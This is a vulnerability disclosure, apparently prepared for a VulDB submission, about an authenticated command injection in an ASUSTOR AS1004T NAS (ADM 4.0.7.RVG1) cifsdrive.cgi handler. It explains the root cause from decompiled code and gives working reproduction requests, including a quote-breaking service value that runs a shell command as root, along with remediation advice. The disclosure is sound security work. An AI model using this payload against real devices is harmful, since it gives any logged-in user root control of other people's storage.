# [CVE-TBD] ASUSTOR AS1004T ADM 4.0.7.RVG1 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS1004T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in ASUSTOR AS1004T firmware ADM 4.0.7.RVG1. The personal CIFS drive handler /portal/apis/accessControl/cifsdrive.cgi accepts the "service" parameter in its test_connect action after a session check that only requires any authenticated user (Revive_Session(agent, 0)). The value is passed to Test_Cifs_Drive_Connection() in libservice.so.0.0, where Check_Cifs_Service_String_Format() only enforces a //host/share shape and does not reject double quotes or shell separators. The library then builds "/usr/builtin/bin/smbclient -@ \"%s\" ... " and "/usr/builtin/sbin/mount.cifs ... \"%s\" \"%s\"" with the service string inside literal double quotes and executes the result through As_Popen(), which calls popen(). As_Popen() only backslash-escapes the backtick and the dollar sign, so a value such as //127.0.0.1/s";/bin/touch /tmp/pwn;" closes the application quote and runs an arbitrary command as the CGI account, which is root. Reproduction: log in as any non-administrator account, then POST /portal/apis/accessControl/cifsdrive.cgi?sid=<sid> with act=test_connect&guest=1&service=%2F%2F127.0.0.1%2Fs%22%3B%2Fbin%2Ftouch+%2Ftmp%2Fpwn%3B%22; the response reports a failed mount, but /tmp/pwn has been created. The SMB server does not need to be reachable, and every subsequent CIFS mount attempt with the same service string executes the injected command again. A regular user obtains root command execution on the NAS. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The ADM management portal exposes a personal CIFS drive feature through
`/portal/apis/accessControl/cifsdrive.cgi`. The `test_connect` action verifies only that the request
carries a valid session (`Revive_Session(agent, 0)`, the non-administrator variant) and forwards the
`service` request parameter to the CIFS helper library. The helper validates the string with
`Check_Cifs_Service_String_Format()`, which accepts `//host/share` forms but performs no character
filtering for quotes or shell metacharacters. It then interpolates the value into two shell command
lines that are executed with `popen()`. The library's generic "escaping" helper only escapes the
backtick and the dollar sign, so a double quote in the service string terminates the application's
quoting and a semicolon starts a new command. The injected command runs with the privileges of the
CGI process, which is root.

### Affected Product

- Vendor: ASUSTOR
- Product: AS1004T (4-bay ARM NAS, Marvell Armada 370)
- Firmware: ADM **4.0.7.RVG1** (2024-07-16), image `ARM_4.0.7.RVG1.img`,
  SHA-256 `20f3fcd0090bb50d472105add1a432ede95a5dbcdcb8c63d32089a4668b60b85`
- Component: `/usr/builtin/webman/portal/apis/accessControl/cifsdrive.cgi` (ARM32 EABI5, stripped)
  and `/usr/lib/libservice.so.0.0`
- Web front end: lighttpd 1.4.58, TCP/8000 HTTP and TCP/8001 HTTPS
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

- Type: OS command injection (**CWE-78**), quoting breakout (**CWE-88**)
- Entry point: `POST /portal/apis/accessControl/cifsdrive.cgi`, `act=test_connect`
- Authentication: `O_CGI_AGENT::Revive_Session(agent, 0)` - any valid session, no administrator
  membership required
- Vulnerable functions:
  - `Test_Cifs_Drive_Connection` (`0x93860`, libservice.so.0.0)
  - `sub_8EB00` (`0x8EB00`, libservice.so.0.0), command construction and `As_Popen`
  - `As_Popen` (`0x20C8C`, libgeneral.so.0.0) -> `popen`
  - `Try_Escaping_Characters_To_Avoid_Command_Injection` (`0x20AF0`, libgeneral.so.0.0)

The CGI reads the parameter and forwards it without sanitization:

```c
/* cifsdrive.cgi main, test_connect branch */
v40 = (const char *)O_CGI_AGENT::Get_Param((O_CGI_AGENT *)v224, "service");
...
v106 = Test_Cifs_Drive_Connection(v103, v41, v86, v105, v104, v84);
```

The library validates only the `//host/share` shape:

```c
/* Test_Cifs_Drive_Connection, 0x93860 */
v11 = Check_Cifs_Service_String_Format(0, v6, &v21);
if ( v11 < 0 ) { ... return -159; }
...
Conf_File_String_Value = sub_8EB00(a1 | 1, a3, a4, a5, -1, 0, v6, s, 5003, &v19);
```

and interpolates the service string into a shell command line inside double quotes:

```c
/* sub_8EB00, 0x8EB00 */
snprintf(v10, v9,
  "/usr/builtin/bin/smbclient -@ \"%s\" -g -t 10 -N --option=\"client min protocol\"=\"%s\" "
  "--option=\"client max protocol\"=\"%s\" 2>/dev/null",
  a1, v8, v8);
...
v16 = (FILE *)As_Popen(v11, "r");
```

```c
/* sub_8EB00 mount stage */
snprintf(vcmd, ..., "/usr/builtin/sbin/mount.cifs -o guest,uid=%d,gid=%d,vers=%s,%s \"%s\" \"%s\" 2>&1", ...);
```

```c
/* libgeneral.so.0.0, As_Popen */
v6 = Try_Escaping_Characters_To_Avoid_Command_Injection(a1, (char **)&ptr);
if ( !v6 )
  v3 = (const char *)ptr;
v2 = popen(v3, modes);
```

`Try_Escaping_Characters_To_Avoid_Command_Injection` walks the string and escapes only two
characters:

```c
if ( strchr("`$", v6) && (v7 & 1) == 0 )
  ++v4;      /* backslash inserted before ` and $ only */
```

The double quote, semicolon, pipe, ampersand, newline and redirections are never examined.

### Authentication Requirements and Attack Conditions

- The attacker needs a valid ADM session. Any local or domain account is sufficient; no
  administrator membership is checked on this path (`Revive_Session(agent, 0)`).
- Network access to the ADM HTTP/HTTPS port is required (TCP/8000 or TCP/8001 by default).
- No SMB server, share, credentials or prior configuration is required: the injected command is
  parsed by the shell before the client attempts the connection.
- The CGI runs as root, so the injected command executes as root.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`.

1. Obtain a session for any account:

   ```
   POST /portal/apis/login.cgi
   Content-Type: application/x-www-form-urlencoded

   act=login&account=user1&password=Passw0rd%21&stay=1
   ```

   The response contains `"sid": "<sid>"` and `"isadministrators": false`.

2. Send the malicious service string:

   ```
   POST /portal/apis/accessControl/cifsdrive.cgi?sid=<sid>
   Content-Type: application/x-www-form-urlencoded

   act=test_connect&guest=1&service=%2F%2F127.0.0.1%2Fs%22%3B%2Fbin%2Ftouch+%2Ftmp%2Fpwn%3B%22
   ```

   The handler answers with `{"success": false, "error_code": 5018, ...}` because the mount fails,
   but the command `/bin/touch /tmp/pwn` has already been executed by the shell.

3. Verify: `/tmp/pwn` exists on the NAS. A benign `service=//127.0.0.1/s` creates no file.

The decoded command line produced by the library is:

```
/usr/builtin/bin/smbclient -@ "//127.0.0.1/s";/bin/touch /tmp/pwn;"" -g -t 10 -N --option="client min protocol"="SMB2" --option="client max protocol"="SMB2" 2>/dev/null
```

### Observed Results and Evidence

In a rehosted ADM 4.0.7.RVG1 environment (original ARM CGI binaries under qemu-arm user-mode
emulation, lighttpd 1.4.58 from the same firmware), with a non-administrator account:

```
HTTP/1.1 200 OK
Content-type: text/plain; charset=utf-8

{ "success": false, "error_code": 5018, "error_msg": "Unable to mount the specified service. (-61)" }

$ ls -l /tmp/cifs_pwn
-rw-r--r-- 1 root root 0 ... /tmp/cifs_pwn
```

The same account was rejected with `{"success": false, "error_code": 5000}` by an
administrator-only endpoint, confirming that no administrator privilege was used.

### Security Impact

A low-privileged authenticated user executes arbitrary commands as root on the NAS. This breaks
the intended privilege separation between portal users and the operating system: the attacker can
read or modify every volume and share (including other users' home directories and backups),
replace firmware-update staging data, install persistence in the root filesystem or scheduled
tasks, alter accounts and configuration, and stop or reboot the device. The injected string is also
stored as the CIFS drive service of the user, so the command executes again whenever the mount is
retried.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CWE-88: Improper Neutralization of Argument Delimiters in a Command ('Argument Injection')
- CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

- Searched the ASUSTOR security advisory index (AS-2021-001 through AS-2026-011), the NVD/CVE.org
  records referenced from those advisories (including CVE-2026-6644, CVE-2026-24932 through
  CVE-2026-24936, CVE-2025-7378, CVE-2025-7380, CVE-2025-7618, CVE-2025-13052, CVE-2025-13053,
  CVE-2026-3100, CVE-2026-3179), and the public ASUSTOR command-injection disclosure for
  `music.cgi` (Full Disclosure, October 2026). None describes the personal CIFS drive handler,
  `test_connect`, or the `smbclient`/`mount.cifs` command construction.
- The ASUSTOR advisories that describe command injection cover the PPTP VPN client (CVE-2026-6644)
  and a configuration-file injection issue (CVE-2025-7378); both are different components with
  different root causes.
- The public `music.cgi` disclosure (Full Disclosure, October 2026) documents the same low-level
  helper weakness: `As_System`/`As_Popen` escape only the backtick and the dollar sign. This report
  documents a distinct vulnerable component with a different CGI program, a different library
  function and command line (`smbclient`/`mount.cifs`), and a different privilege requirement (any
  authenticated user, not a media-library user). It is submitted as a component-specific
  vulnerability; if the assigning CNA considers both instances a single root cause, this report
  should be merged with that disclosure and not assigned a separate identifier.

### Suggested Remediation

- Do not build shell command lines for `smbclient`/`mount.cifs`; use `fork`/`execv` with an
  argument vector.
- Validate the `service` parameter against a strict allow-list (host name or IP, one slash, share
  name limited to a safe character set) before any use.
- Replace `As_Popen`/`As_System` with argument-vector execution across the management portal.
- Enforce administrator privileges for all configuration-changing CIFS actions.
- Run the management CGI processes under an unprivileged service account.

### Disclosure Status

- Vendor notification: not yet sent for this report.
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
